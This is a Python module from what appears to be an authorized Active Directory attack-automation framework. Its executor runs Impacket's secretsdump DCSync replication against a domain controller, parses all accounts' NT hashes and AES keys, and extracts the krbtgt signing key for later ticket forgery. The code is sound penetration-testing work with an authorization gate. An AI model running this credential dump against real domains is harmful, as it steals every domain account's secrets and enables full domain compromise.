"""Full-domain NTDS credential replication (OCD ``dom_admin / Dump ntds.dit``).

Impacket's DRSUAPI ``-just-dc`` path reads domain credentials without creating a
remote NTDS file. Complete account records are held in memory for credential
threading; the public receipt contains only a count and a presence predicate.
"""
from __future__ import annotations

import re
from pathlib import Path

from .. import proof, states
from ..recommend import ParamValue, values
from .base import (CAP_AES_KEY, CAP_NONE, CAP_NT_HASH, Capability, ExecutorContext,
                   SecretReveal, StepRecord, ValidationExecutor, redact_argv)
from .dcsync import DCSyncExecutor, _extract_krbtgt_signing_key


_NT_RECORD = re.compile(
    r"^\s*([^\s:]+):\d+:([0-9a-f]{32}):([0-9a-f]{32}):::\s*$", re.I | re.M)
_AES_RECORD = re.compile(
    r"^\s*([^\s:]+):(aes(?:128|256)-cts-hmac-sha1-96):([0-9a-f]+)\s*$", re.I | re.M)


def _account(principal: str) -> str:
    return principal.rsplit("\\", 1)[-1].rsplit("/", 1)[-1].casefold()


class NTDSDumpExecutor(DCSyncExecutor):
    technique = "NTDS-DUMP"
    technique_class = "domain_dump"
    terminal_kind = "replication_dump"
    mutating = False
    verified_recipe = True
    recovers_credentials = True
    pre = frozenset({states.DC_TGT, states.DA_CREDS})
    eff = frozenset({states.S_DOMAIN_HASHES, states.KRBTGT})
    recipe_ref = ("impacket-secretsdump -just-dc -dc-ip <dc> <auth>@<dc>; "
                  "complete domain account records prove a full DRSUAPI dump")

    def steps_preview(self, ctx, finding, params) -> list[str]:
        host = values(params)["dc_host"]
        return [f"impacket-secretsdump -just-dc -dc-ip {ctx.config.dc_ip} "
                f"<credential>@{host} (full-domain DRSUAPI read)"]

    def execute(self, ctx: ExecutorContext, finding,
                params: dict[str, ParamValue]) -> dict:
        cfg = ctx.config
        dc_host = values(params)["dc_host"]
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": True}}
        artifact = {"steps": [], "gate": gate, "mutation": mutation,
                    "terminal_fact": None, "complete": False, "errors": [],
                    "_reveal": []}
        ctx._pending_reveal_artifact = artifact

        verdict = ctx.authorizer.authorize("ntds_dump", {"dc_host": dc_host})
        if verdict == "denied":
            gate.update(classifier="denied", op="ntds_dump")
            artifact["errors"].append("gate_denied:ntds_dump")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="ntds_dump")

        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        argv = self._secretsdump_argv(cfg, dc_host, ctx.input_caps, all_domain=True)
        res = ctx.runner.run(argv, env=dict(ctx.env) if ctx.env else None,
                             timeout=cfg.tool_timeout_s, cwd=str(ctx.output_dir))
        output = (res.stdout or "") + "\n" + (res.stderr or "")
        records = _NT_RECORD.findall(output)
        artifact["_reveal"].extend(
            SecretReveal(self.technique, "nt_hash", principal, nt.lower())
            for principal, _, nt in records)
        artifact["_reveal"].extend(
            SecretReveal(self.technique, "aes_key", principal, value.lower())
            for principal, algorithm, value in _AES_RECORD.findall(output)
            if len(value) == (64 if "256" in algorithm else 32))

        # A krbtgt-only DCSync response cannot pass as a domain dump. The tool
        # must finish normally and return complete NT records for distinct users.
        accounts = {_account(principal) for principal, _, _ in records}
        complete = bool(res.returncode == 0 and not res.error and not res.timed_out
                        and "krbtgt" in accounts and len(accounts) >= 2)
        artifact["steps"].append(StepRecord(
            name="ntds_domain_replication", ok=complete, argv_display=redact_argv(argv),
            returncode=res.returncode,
            note="domain account records recovered" if complete
                 else "full-domain replication not confirmed").as_step())
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=complete,
            predicate=f"DRSUAPI-replicated domain credentials from {dc_host}",
            proof_token=proof.proof_token(self.technique, cfg.domain, dc_host,
                                          "domain_credentials_replicated"),
            extra={"account_count": len(accounts)})
        artifact["complete"] = complete
        if not complete:
            artifact["errors"].append("domain_dump_not_confirmed")
        if complete:
            key, kind = _extract_krbtgt_signing_key(output)
            if key:
                artifact["_krbtgt_signing_key"] = key
                artifact["_krbtgt_signing_kind"] = kind
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        credentials = ValidationExecutor.produced(self, ctx, finding, params, artifact)
        if not artifact.get("complete"):
            return credentials
        products = [Capability(state=states.S_DOMAIN_HASHES, channel=CAP_NONE,
                               value=artifact["terminal_fact"]["account_count"],
                               source_technique=self.technique)]
        key = artifact.get("_krbtgt_signing_key")
        if key:
            channel = CAP_AES_KEY if artifact.get("_krbtgt_signing_kind") == "aes" else CAP_NT_HASH
            products.append(Capability(state=states.KRBTGT, channel=channel,
                                       value=key, principal="krbtgt",
                                       source_technique=self.technique))
        return products + credentials
